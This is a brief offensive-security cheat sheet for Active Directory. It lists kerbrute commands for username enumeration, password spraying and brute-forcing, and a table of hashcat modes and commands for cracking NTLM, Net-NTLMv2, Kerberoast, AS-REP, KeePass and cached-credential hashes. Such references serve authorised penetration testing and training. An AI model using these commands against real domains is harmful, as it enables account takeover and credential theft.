# Kerbrute & Hashcat Cheatsheet

---

## Kerbrute

```bash
# Enumerate valid domain usernames (no lockout increment)
kerbrute userenum --dc <DC_IP> -d <DOMAIN> users.txt -o valid_users.txt

# Spray one password across all users
kerbrute passwordspray --dc <DC_IP> -d <DOMAIN> valid_users.txt 'Spring2026!'

# Brute-force a single user (watch lockout policy!)
kerbrute bruteuser --dc <DC_IP> -d <DOMAIN> passwords.txt <USER>
```

---

## Hashcat Modes for Active Directory

| Artifact | Hashcat Mode | Example Command |
| :--- | :---: | :--- |
| **NTLM** (SAM / NTDS / UnPAC) | `1000` | `hashcat -m 1000 ntlm.txt wordlist.txt` |
| **Net-NTLMv2** (Responder) | `5600` | `hashcat -m 5600 netntlmv2.txt wordlist.txt` |
| **Kerberoast RC4** (`$krb5tgs$23$`) | `13100` | `hashcat -m 13100 kerberoast.txt wordlist.txt -r best64.rule` |
| **Kerberoast AES-128** (`$krb5tgs$17$`) | `19600` | `hashcat -m 19600 kerberoast.txt wordlist.txt` |
| **Kerberoast AES-256** (`$krb5tgs$18$`) | `19700` | `hashcat -m 19700 kerberoast.txt wordlist.txt` |
| **AS-REP Roast** (`$krb5asrep$23$`) | `18200` | `hashcat -m 18200 asrep.txt wordlist.txt -r best64.rule` |
| **KeePass (`.kdbx`)** | `13400` | `hashcat -m 13400 kp.hash wordlist.txt` |
| **Domain Cached Creds v2 (DCC2)** | `2100` | `hashcat -m 2100 dcc2.txt wordlist.txt` |

